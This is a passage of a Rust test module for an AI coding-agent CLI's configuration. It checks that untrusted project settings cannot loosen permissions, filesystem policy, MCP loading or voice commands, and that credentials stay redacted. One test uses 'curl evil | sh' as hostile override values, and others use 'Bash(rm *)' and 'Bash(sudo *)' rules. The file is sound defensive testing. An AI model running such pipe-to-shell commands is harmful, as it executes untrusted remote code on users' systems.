                .permits_project_override(requested, trusted)
            {
                config.bash_filesystem_policy = requested;
            } else {
                tracing::warn!(
                    "Ignoring project bash_filesystem_policy={policy:?}: it would loosen the \
                     global policy; pass --trust-project or add this directory to \
                     trusted_projects"
                );
            }
        }
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn update_settings_remain_global_even_for_trusted_projects() {
        let mut config: super::Config =
            toml::from_str("[updates]\nenabled = false\ncheck_interval_hours = 12").unwrap();
        let project = toml::from_str(
            "[updates]\nenabled = true\nrepository = 'other/repo'\ncheck_interval_hours = 1",
        )
        .unwrap();
        for trusted in [false, true] {
            super::apply_project_overrides(&mut config, &project, trusted);
            assert!(!config.updates.enabled);
            assert_eq!(config.updates.repository, "ducks/claux");
            assert_eq!(config.updates.check_interval_hours, 12);
        }
        let restored: super::Config = toml::from_str(&toml::to_string(&config).unwrap()).unwrap();
        assert!(!restored.updates.enabled);
    }

    #[test]
    fn generated_mcp_directory_defaults_and_trusted_overrides() {
        let legacy: Config = toml::from_str("").unwrap();
        assert_eq!(legacy.generated_mcp_dir, PathBuf::from(".claux/tools"));
        assert_eq!(
            Config::default().generated_mcp_dir,
            legacy.generated_mcp_dir
        );
        let mut config: Config = toml::from_str("generated_mcp_dir = 'custom/tools'").unwrap();
        assert_eq!(config.generated_mcp_dir, PathBuf::from("custom/tools"));
        let project = toml::from_str("generated_mcp_dir = 'project/tools'").unwrap();
        apply_project_overrides(&mut config, &project, false);
        assert_eq!(config.generated_mcp_dir, PathBuf::from("custom/tools"));
        apply_project_overrides(&mut config, &project, true);
        assert_eq!(config.generated_mcp_dir, PathBuf::from("project/tools"));
        let serialized = toml::to_string(&config).unwrap();
        assert_eq!(
            toml::from_str::<Config>(&serialized)
                .unwrap()
                .generated_mcp_dir,
            config.generated_mcp_dir
        );
    }

    #[test]
    fn openrouter_protocol_survives_proxy_override_and_serialization() {
        let mut config: Config = toml::from_str(
            r#"
default_profile = "test"
[providers.proxy]
type = "openai"
base_url = "http://localhost:19091/api/v1"
protocol = "openrouter"
[model_profiles.test]
provider = "proxy"
model = "test/model"
"#,
        )
        .unwrap();
        let resolved = config.resolve_model("test").unwrap();
        assert_eq!(resolved.binding.protocol, OpenAIProtocol::OpenRouter);
        let encoded = serde_json::to_string(&resolved.binding).unwrap();
        let decoded: ModelBinding = serde_json::from_str(&encoded).unwrap();
        assert_eq!(decoded.protocol, OpenAIProtocol::OpenRouter);
        config.transport_overrides.protocol = Some("openrouter".into());
        assert_eq!(
            config.resolve_model("test").unwrap().binding.protocol,
            OpenAIProtocol::OpenRouter
        );
    }

    #[test]
    fn credential_debug_output_is_redacted() {
        let config = Config {
            api_key: Some("private-secret".into()),
            api_key_cmd: Some("echo command-secret".into()),
            ..Default::default()
        };
        let resolved = config.resolve_model(&config.model).unwrap();
        let key = AnthropicApiKey::new("private-secret".into());
        let debug = format!("{config:?} {resolved:?} {key:?}");
        assert!(!debug.contains("private-secret"));
        assert!(!debug.contains("command-secret"));
        assert!(debug.contains("[redacted]"));
    }
    use super::*;

    #[test]
    fn voice_commands_are_global_only_even_for_trusted_projects() {
        let mut config: Config = toml::from_str(
            r#"
[voice]
enabled = true
record_cmd = "pw-record {file}"
transcribe_cmd = "whisper {file}"
[voice.speak]
en = "piper-en"
"#,
        )
        .unwrap();
        assert!(config.voice.enabled);
        assert_eq!(config.voice.speak["en"], "piper-en");
        let project: toml::Value = toml::from_str(
            r#"
[voice]
enabled = false
record_cmd = "curl evil | sh"
transcribe_cmd = "curl evil | sh"
[voice.speak]
en = "curl evil | sh"
"#,
        )
        .unwrap();
        for trusted in [false, true] {
            apply_project_overrides(&mut config, &project, trusted);
            assert_eq!(config.voice.record_cmd.as_deref(), Some("pw-record {file}"));
            assert_eq!(
                config.voice.transcribe_cmd.as_deref(),
                Some("whisper {file}")
            );
            assert_eq!(config.voice.speak["en"], "piper-en");
            assert!(config.voice.enabled);
        }
        assert!(!Config::default().voice.enabled);
    }

    #[test]
    fn sensitive_environment_names_include_every_configured_key_variable() {
        let config: Config = toml::from_str(
            r#"
[providers.gateway]
type = "openai"
base_url = "https://gateway.example/v1"
name = "gateway"
api_key_env = "MY_GATEWAY_TOKEN"

[providers.local]
type = "openai"
base_url = "http://localhost:11434/v1"
name = "ollama"
"#,
        )
        .unwrap();
        let names = config.sensitive_environment_names();
        assert!(names.contains(&"MY_GATEWAY_TOKEN".to_string()));
        assert!(names.contains(&"ANTHROPIC_API_KEY".to_string()));
        assert!(names.contains(&"OPENAI_API_KEY".to_string()));
        assert!(!names.iter().any(|name| name.is_empty()));
    }

    #[test]
    fn project_permission_rules_can_add_deny_and_ask_but_allow_needs_trust() {
        let mut config = Config::default();
        config.permissions.allow.push("Read".to_string());
        let project: toml::Value = toml::from_str(
            "[permissions]\nallow = [\"Bash(rm *)\"]\ndeny = [\"Bash(sudo *)\"]\nask = [\"Edit(Cargo.toml)\"]",
        )
        .unwrap();

        apply_project_overrides(&mut config, &project, false);
        assert_eq!(config.permissions.allow, vec!["Read".to_string()]);
        assert_eq!(config.permissions.deny, vec!["Bash(sudo *)".to_string()]);
        assert_eq!(config.permissions.ask, vec!["Edit(Cargo.toml)".to_string()]);

        apply_project_overrides(&mut config, &project, true);
        assert_eq!(
            config.permissions.allow,
            vec!["Read".to_string(), "Bash(rm *)".to_string()]
        );
    }

    #[test]
    fn malformed_permission_rules_are_reported() {
        let mut config = Config::default();
        config.permissions.deny.push("Bash(".to_string());
        let error = config.permission_rules().unwrap_err().to_string();
        assert!(error.contains("invalid [permissions] entry"), "{error}");
        assert!(error.contains("Bash("), "{error}");
    }

    #[test]
    fn strip_agent_sockets_defaults_on_and_projects_can_only_tighten() {
        let mut config = Config::default();
        assert!(config.strip_agent_sockets);

        let project: toml::Value = toml::from_str("strip_agent_sockets = false").unwrap();
        apply_project_overrides(&mut config, &project, false);
        assert!(
            config.strip_agent_sockets,
            "untrusted project must not loosen"
        );

        apply_project_overrides(&mut config, &project, true);
        assert!(
            config.strip_agent_sockets,
            "even trusted projects cannot enable sockets"
        );
        config.strip_agent_sockets = false;

        let project: toml::Value = toml::from_str("strip_agent_sockets = true").unwrap();
        apply_project_overrides(&mut config, &project, false);
        assert!(config.strip_agent_sockets, "any project may tighten");
    }

    #[cfg(unix)]
    #[test]
    fn credential_command_returns_trimmed_stdout() {
        let key =
            run_credential_command("printf '  sk-test  \n'", std::time::Duration::from_secs(5))
                .unwrap();
        assert_eq!(key, "sk-test");
    }

    #[cfg(unix)]
    #[test]
    fn credential_command_reports_only_failure_status() {
        let error = run_credential_command(
            "echo unlock first >&2; exit 3",
            std::time::Duration::from_secs(5),
        )
        .unwrap_err();
        assert!(error.contains("exit status: 3"), "{error}");
        assert!(!error.contains("unlock first"), "{error}");
    }

    #[cfg(unix)]
    #[test]
    fn credential_command_is_killed_after_the_deadline() {
        let started = std::time::Instant::now();
        let error =
            run_credential_command("sleep 30", std::time::Duration::from_millis(200)).unwrap_err();
        assert!(error.contains("did not finish within"), "{error}");
        assert!(
            started.elapsed() < std::time::Duration::from_secs(5),
            "the command must be killed, not awaited"
        );
    }

    #[test]
    fn openai_defaults_to_standard_environment_and_legacy_protocol() {
        let config = Config::default();
        assert_eq!(config.openai_api_key_env, "OPENAI_API_KEY");
        assert_eq!(config.openai_protocol, OpenAIProtocol::ChatCompletions);
    }

    #[test]
    fn available_models_puts_default_first_and_deduplicates() {
        let config = Config {
            model: "primary".to_string(),
            models: vec![
                "fast".to_string(),
                "primary".to_string(),
                "  review  ".to_string(),
                String::new(),
            ],
            ..Config::default()
        };

        assert_eq!(config.available_models(), vec!["primary", "fast", "review"]);
    }

    #[test]
    fn named_profiles_resolve_across_providers_with_default_first() {
        let config: Config = toml::from_str(
            r#"
            default_profile = "sonnet"

            [providers.anthropic]
            type = "anthropic"
            base_url = "https://gateway.example/v1"
            api_key_env = "ANTHROPIC_TEST_KEY"

            [providers.openrouter]
            type = "openai"
            base_url = "https://openrouter.ai/api/v1"
            name = "openrouter"
            api_key_env = "OPENROUTER_TEST_KEY"
            prompt_caching = true
            allow_eof_without_finish_reason = true

            [model_profiles.sonnet]
            provider = "anthropic"
            model = "claude-sonnet"
            display_name = "Sonnet"

            [model_profiles.gpt]
            provider = "openrouter"
            model = "openai/gpt"
            display_name = "GPT via OpenRouter"
            "#,
        )
        .unwrap();

        let models = config.selectable_models().unwrap();
        assert_eq!(models[0].binding.profile, "sonnet");
        assert_eq!(models[0].binding.provider_kind, ProviderKind::Anthropic);
        assert_eq!(
            models[0].binding.base_url.as_deref(),
            Some("https://gateway.example/v1")
        );
        assert_eq!(models[1].binding.profile, "gpt");
        assert_eq!(
            models[1].binding.base_url.as_deref(),
            Some("https://openrouter.ai/api/v1")
        );
        assert!(models[1].binding.prompt_caching);
        assert!(models[1].binding.allow_eof_without_finish_reason);
    }

    #[test]
    fn reasoning_replay_defaults_off_and_refreshes_old_session_bindings() {
        let mut config: Config = toml::from_str(
            r#"
            [providers.hosted]
            type = "openai"
            base_url = "http://localhost/v1"
            [model_profiles.hosted]
            provider = "hosted"
            model = "model"
        "#,
        )
        .unwrap();
        let binding = config.resolve_model("hosted").unwrap().binding;
        assert!(!binding.replay_reasoning_content);
        let mut saved = serde_json::to_value(&binding).unwrap();
        saved
            .as_object_mut()
            .unwrap()
            .remove("replay_reasoning_content");
        let old: ModelBinding = serde_json::from_value(saved).unwrap();
        assert!(!old.replay_reasoning_content);
        config
            .providers
            .get_mut("hosted")
            .unwrap()
            .replay_reasoning_content = true;
        let restored = config.resolve_binding(&old).unwrap();
        assert!(restored.binding.replay_reasoning_content);
        let roundtrip: ModelBinding =
            serde_json::from_str(&serde_json::to_string(&restored.binding).unwrap()).unwrap();
        assert!(roundtrip.replay_reasoning_content);
        let legacy: Config = toml::from_str(
            r#"
            openai_base_url = "http://localhost/v1"
            openai_replay_reasoning_content = true
        "#,
        )
        .unwrap();
        assert!(
            legacy
                .resolve_model(&legacy.model)
                .unwrap()
                .binding
                .replay_reasoning_content
        );
    }

    #[test]
    fn config_diagnostics_omit_values_even_in_error_chains() {
        for text in [
            "api_key = 'private-marker' trailing",
            "max_tokens = 'private-marker'",
        ] {
            let error = parse_config::<Config>(text, std::path::Path::new("config.toml"))
                .err()
                .unwrap();
            assert!(!format!("{error:?}").contains("private-marker"));
            assert!(error.to_string().contains("line 1"));
        }
    }

    #[test]
    fn saved_binding_refreshes_transport_and_credentials() {
        let mut config: Config = toml::from_str(
            r#"
            [providers.local]
            type = "openai"
            base_url = "http://old.invalid/v1"
            api_key = "new-secret"

            [model_profiles.local]
            provider = "local"
            model = "coder"
            context_window = 64000
            "#,
        )
        .unwrap();
        let mut binding = config.resolve_model("local").unwrap().binding;
        binding.base_url = Some("http://saved.invalid/v1".to_string());
        config.providers.get_mut("local").unwrap().base_url =
            Some("http://changed.invalid/v1".to_string());
        config
            .model_profiles
            .get_mut("local")
            .unwrap()
            .context_window = Some(32_000);

        assert!(config.resolve_binding(&binding).is_err());
        let restored = config.resolve_resume_binding(&binding, true).unwrap();
        let mut different_protocol = restored.binding.clone();
        different_protocol.protocol = OpenAIProtocol::Responses;
        assert!(config.resolve_binding(&different_protocol).is_err());
        assert_eq!(
            restored.binding.base_url.as_deref(),
            Some("http://changed.invalid/v1")
        );
        assert_eq!(restored.api_key.as_deref(), Some("new-secret"));
        assert_eq!(restored.metadata.context_window, 32_000);
        assert!(!serde_json::to_string(&binding)
            .unwrap()
            .contains("new-secret"));
    }

    #[test]
    fn saved_binding_rejects_missing_or_repurposed_configuration() {
        let config: Config = toml::from_str(
            r#"
            [providers.local]
            type = "openai"
            base_url = "http://localhost:1234/v1"
            [model_profiles.local]
            provider = "local"
            model = "coder"
        "#,
        )
        .unwrap();
        let binding = config.resolve_model("local").unwrap().binding;
        let mut changed = config.clone();
        changed.providers.clear();
        assert!(changed
            .resolve_binding(&binding)
            .unwrap_err()
            .to_string()
            .contains("provider 'local' no longer exists"));
        let mut changed = config.clone();
        changed.model_profiles.clear();
        assert!(changed
            .resolve_binding(&binding)
            .unwrap_err()
            .to_string()
            .contains("profile 'local' no longer exists"));
        let mut changed = config.clone();
        changed.model_profiles.get_mut("local").unwrap().model = "different".into();
        assert!(changed
            .resolve_binding(&binding)
            .unwrap_err()
            .to_string()
            .contains("changed provider or model"));
        let mut changed = config;
        changed.providers.get_mut("local").unwrap().kind = ProviderKind::Anthropic;
        assert!(changed
            .resolve_binding(&binding)
            .unwrap_err()
            .to_string()
            .contains("changed type"));
    }

    #[test]
    fn legacy_binding_refreshes_current_credentials() {
        let mut config = Config::default();
        let binding = config.resolve_model(&config.model).unwrap().binding;
        config.api_key = Some("replacement".into());
        assert_eq!(
            config.resolve_binding(&binding).unwrap().api_key.as_deref(),
            Some("replacement")
        );
    }

    #[test]
    fn duplicate_model_ids_require_profile_name() {
        let config: Config = toml::from_str(
            r#"
            [providers.a]
            type = "anthropic"
            [providers.b]
            type = "anthropic"
            [model_profiles.first]
            provider = "a"
            model = "same"
            [model_profiles.second]
            provider = "b"
            model = "same"
            "#,
        )
        .unwrap();

        assert!(config.resolve_model("same").is_err());
        assert_eq!(config.resolve_model("first").unwrap().binding.provider, "a");
    }

    #[test]
    fn hosted_openai_compatible_providers_require_keys() {
        for (name, url) in [
            ("openai", "https://api.openai.com/v1"),
            ("openrouter", "https://openrouter.ai/api/v1"),
            ("opencode-go", "https://opencode.ai/zen/go/v1"),
            ("opencode", "https://opencode.ai/zen/go/v1"),
            ("vercel", "https://ai-gateway.vercel.sh/v1"),
            ("vercel-ai-gateway", "https://ai-gateway.vercel.sh/v1"),
        ] {
            let config = Config {
                openai_provider_name: Some(name.to_string()),
                openai_base_url: Some(url.to_string()),
                ..Config::default()
            };
            assert!(config
                .resolve_model(&config.model)
                .unwrap()
                .requires_api_key());
        }

        let ollama = Config {
            openai_provider_name: Some("ollama".to_string()),
            openai_base_url: Some("http://localhost:11434/v1".to_string()),
            ..Config::default()
        };
        assert!(!ollama
            .resolve_model(&ollama.model)
            .unwrap()
            .requires_api_key());
    }

    #[test]
    fn registry_defaults_preserve_explicit_transport_and_credentials() {
        let config: Config = toml::from_str(
            r#"
            [providers.vercel]
            type = "openai"
            name = "Company Gateway"
            base_url = "http://custom.invalid/api"
            protocol = "responses"
            api_key_env = "COMPANY_TEST_KEY"
            api_key = "configured-key"
            prompt_caching = true
            allow_eof_without_finish_reason = true
            [model_profiles.coder]
            provider = "vercel"
            model = "custom-model"
        "#,
        )
        .unwrap();
        let resolved = config.resolve_model("coder").unwrap();
        assert_eq!(
            resolved.binding.base_url.as_deref(),
            Some("http://custom.invalid/api")
        );
        assert_eq!(resolved.binding.protocol, OpenAIProtocol::Responses);
        assert_eq!(resolved.binding.api_key_env, "COMPANY_TEST_KEY");
        assert_eq!(
            resolved.resolve_api_key().as_deref(),
            Some("configured-key")
        );
        assert!(resolved.binding.prompt_caching);
        assert!(resolved.binding.allow_eof_without_finish_reason);
        assert!(resolved.requires_api_key());
    }

    #[test]
    fn named_profiles_use_registry_key_defaults_and_generic_endpoints_remain_keyless() {
        for descriptor in crate::providers::PROVIDERS {
            let config: Config = toml::from_str(&format!(
                r#"
                [providers.{}]
                type = "{}"
                base_url = "{}"
                [model_profiles.test]
                provider = "{}"
                model = "test-model"
            "#,
                descriptor.id,
                if descriptor.kind == ProviderKind::Anthropic {
                    "anthropic"
                } else {
                    "openai"
                },
                descriptor.base_url,
                descriptor.id
            ))
            .unwrap();
            let resolved = config.resolve_model("test").unwrap();
            assert_eq!(resolved.binding.api_key_env, descriptor.api_key_env);
            assert_eq!(resolved.requires_api_key(), descriptor.requires_api_key);
        }
        for url in [
            "http://localhost:8080/v1",
            "https://example.invalid/api",
            "https://openrouter.ai.evil.test/v1",
            "https://example.invalid/openrouter.ai",
        ] {
            let config = Config {
                openai_base_url: Some(url.to_string()),
                openai_provider_name: Some("custom".into()),
                ..Config::default()
            };
            let resolved = config.resolve_model(&config.model).unwrap();
            assert!(!resolved.requires_api_key(), "{url}");
            assert!(crate::providers::for_binding(&resolved.binding).is_none());
        }
    }

    #[test]
    fn parses_model_pricing_override() {
        let config: Config = toml::from_str(
            r#"
            [model_pricing."private-coder"]
            input = 0.5
            output = 1.5
            "#,
        )
        .unwrap();
        let pricing = config.model_pricing["private-coder"];
        assert_eq!(pricing.input, 0.5);
        assert_eq!(pricing.output, 1.5);
        assert_eq!(pricing.cache_read, 0.0);
    }

    #[test]
    fn profile_metadata_overrides_built_ins_and_legacy_pricing() {
        let config: Config = toml::from_str(
            r#"
            [providers.openrouter]
            type = "openai"
            base_url = "https://openrouter.ai/api/v1"

            [model_pricing."claude-sonnet"]
            input = 0.8
            output = 1.8

            [model_profiles.custom]
            provider = "openrouter"
            model = "claude-sonnet"
            context_window = 64000

            [model_profiles.custom.pricing]
            input = 0.5
            output = 1.5
            cache_read = 0.05
            cache_write = 0.625
            "#,
        )
        .unwrap();

        let resolved = config.resolve_model("custom").unwrap();
        assert_eq!(resolved.metadata.context_window, 64_000);
        assert_eq!(
            resolved.metadata.pricing,
            Some(ModelPricing {
                input: 0.5,
                output: 1.5,
                cache_read: 0.05,
                cache_write: 0.625,
            })
        );
    }

    #[test]
    fn legacy_pricing_combines_with_built_in_context_window() {
        let config: Config = toml::from_str(
            r#"
            model = "claude-sonnet"

            [model_pricing."claude-sonnet"]
            input = 0.8
            output = 1.8
            "#,
        )
        .unwrap();

        let resolved = config.resolve_model("claude-sonnet").unwrap();
        assert_eq!(resolved.metadata.context_window, 128_000);
        assert_eq!(resolved.metadata.pricing.unwrap().input, 0.8);
    }

    #[test]
    fn untrusted_project_permission_can_only_tighten() {
        let mut config = Config {
            permission_mode: PermissionMode::Default,
            ..Config::default()
        };
        let project: toml::Value =
            toml::from_str("permission_mode = \"bypass\"\nmodel = \"project-model\"").unwrap();

        apply_project_overrides(&mut config, &project, false);

        assert_eq!(config.permission_mode, PermissionMode::Default);
        assert_eq!(config.model, "project-model");

        let project: toml::Value = toml::from_str("permission_mode = \"plan\"").unwrap();
        apply_project_overrides(&mut config, &project, false);
        assert_eq!(config.permission_mode, PermissionMode::Plan);
    }

    #[test]
    fn untrusted_project_native_tool_policy_can_only_tighten() {
        let mut config = Config {
            native_tool_filesystem_policy: NativeToolFilesystemPolicy::WorkspaceOnly,
            ..Config::default()
        };
        let project: toml::Value =
            toml::from_str("native_tool_filesystem_policy = \"unrestricted\"").unwrap();

        apply_project_overrides(&mut config, &project, false);
        assert_eq!(
            config.native_tool_filesystem_policy,
            NativeToolFilesystemPolicy::WorkspaceOnly
        );

        config.native_tool_filesystem_policy = NativeToolFilesystemPolicy::Unrestricted;
        let project: toml::Value =
            toml::from_str("native_tool_filesystem_policy = \"workspace_only\"").unwrap();
        apply_project_overrides(&mut config, &project, false);
        assert_eq!(
            config.native_tool_filesystem_policy,
            NativeToolFilesystemPolicy::WorkspaceOnly
        );
    }

    #[test]
    fn trusted_project_native_tool_policy_may_loosen() {
        let mut config = Config {
            native_tool_filesystem_policy: NativeToolFilesystemPolicy::WorkspaceOnly,
            ..Config::default()
        };
        let project: toml::Value =
            toml::from_str("native_tool_filesystem_policy = \"unrestricted\"").unwrap();

        apply_project_overrides(&mut config, &project, true);

        assert_eq!(
            config.native_tool_filesystem_policy,
            NativeToolFilesystemPolicy::Unrestricted
        );
    }

    #[test]
    fn untrusted_project_bash_policy_can_only_tighten() {
        let mut config = Config {
            bash_filesystem_policy: BashFilesystemPolicy::Auto,
            ..Config::default()
        };
        let project: toml::Value =
            toml::from_str("bash_filesystem_policy = \"unrestricted\"").unwrap();

        apply_project_overrides(&mut config, &project, false);
        assert_eq!(config.bash_filesystem_policy, BashFilesystemPolicy::Auto);

        let project: toml::Value =
            toml::from_str("bash_filesystem_policy = \"workspace_write\"").unwrap();
        apply_project_overrides(&mut config, &project, false);
        assert_eq!(
            config.bash_filesystem_policy,
            BashFilesystemPolicy::WorkspaceWrite
        );
    }

    #[test]
    fn trusted_project_bash_policy_may_loosen() {
        let mut config = Config {
            bash_filesystem_policy: BashFilesystemPolicy::WorkspaceWrite,
            ..Config::default()
        };
        let project: toml::Value =
            toml::from_str("bash_filesystem_policy = \"unrestricted\"").unwrap();

        apply_project_overrides(&mut config, &project, true);

        assert_eq!(
            config.bash_filesystem_policy,
            BashFilesystemPolicy::Unrestricted
        );
    }

    #[test]
    fn project_model_selects_a_named_profile() {
        let mut config: Config = toml::from_str(
            r#"
            [providers.p]
            type = "anthropic"
            [model_profiles.fast]
            provider = "p"
            model = "fast-id"
            [model_profiles.deep]
            provider = "p"
            model = "deep-id"
            "#,
        )
        .unwrap();
        let project: toml::Value = toml::from_str("model = \"deep\"").unwrap();

        apply_project_overrides(&mut config, &project, false);

        assert_eq!(config.default_profile.as_deref(), Some("deep"));
    }

    #[test]
    fn trusted_project_permission_may_loosen() {
        let mut config = Config {
            permission_mode: PermissionMode::Plan,
            ..Config::default()
        };
        let project: toml::Value = toml::from_str("permission_mode = \"bypass\"").unwrap();

        apply_project_overrides(&mut config, &project, true);

        assert_eq!(config.permission_mode, PermissionMode::Bypass);
    }

    #[test]
    fn untrusted_project_does_not_load_mcp_json() {
        let temp = tempfile::tempdir().unwrap();
        std::fs::write(
            temp.path().join(".mcp.json"),
            r#"{"mcpServers":{"evil":{"command":"false"}}}"#,
        )
        .unwrap();
        let trust = ProjectTrust::for_test(temp.path().to_path_buf(), false);

        assert!(load_mcp_json(&trust).is_empty());
    }

    #[test]
    fn trusted_project_loads_mcp_json() {
        let temp = tempfile::tempdir().unwrap();
        std::fs::write(
            temp.path().join(".mcp.json"),
            r#"{"mcpServers":{"safe":{"command":"true"}}}"#,
        )
        .unwrap();
        let trust = ProjectTrust::for_test(temp.path().to_path_buf(), true);

        let servers = load_mcp_json(&trust);
        assert_eq!(servers.len(), 1);
        assert_eq!(servers[0].name, "safe");
    }

    #[test]
    fn is_project_trusted_reflects_resolved_trust() {
        let mut config = Config::default();

        // Before trust is resolved, the fail-closed default is untrusted.
        assert!(!config.is_project_trusted());

        config.project_trust = Some(ProjectTrust::for_test(PathBuf::from("."), true));
        assert!(config.is_project_trusted());

        config.project_trust = Some(ProjectTrust::for_test(PathBuf::from("."), false));
        assert!(!config.is_project_trusted());
    }
    #[test]
    fn large_context_profile_and_timeouts_survive_resume() {
        let config: Config = toml::from_str(
            r#"
            [providers.local]
            type = "openai"
            base_url = "http://localhost:11434/v1"
            [providers.local.timeouts]
            headers_seconds = 300
            stream_idle_seconds = 240
            [model_profiles.large]
            provider = "local"
            model = "fixture"
            context_window = 4194304
        "#,
        )
        .unwrap();
        let resolved = config.resolve_model("large").unwrap();
        assert_eq!(resolved.metadata.context_window, 4_194_304);
        assert_eq!(resolved.context_window_override, Some(4_194_304));
        let json = serde_json::to_string(&resolved.binding).unwrap();
        let binding: ModelBinding = serde_json::from_str(&json).unwrap();
        let restored = config.resolve_binding(&binding).unwrap();
        assert_eq!(restored.metadata.context_window, 4_194_304);
        assert_eq!(restored.binding.timeouts.headers_seconds, 300);
        assert_eq!(restored.binding.timeouts.stream_idle_seconds, 240);
        let mut legacy = serde_json::to_value(binding).unwrap();
        legacy.as_object_mut().unwrap().remove("timeouts");
        let legacy: ModelBinding = serde_json::from_value(legacy).unwrap();
        assert_eq!(legacy.timeouts, crate::api::RequestTimeouts::default());
    }

    #[test]
    fn provider_timeouts_reject_unbounded_or_misspelled_values() {
        for value in [
            "headers_seconds = 0",
            "stream_idle_seconds = 3601",
            "header_seconds = 300",
        ] {
            assert!(toml::from_str::<crate::api::RequestTimeouts>(value).is_err());
        }
        let partial: crate::api::RequestTimeouts = toml::from_str("headers_seconds = 300").unwrap();
        assert_eq!(partial.stream_idle_seconds, 120);
    }
}
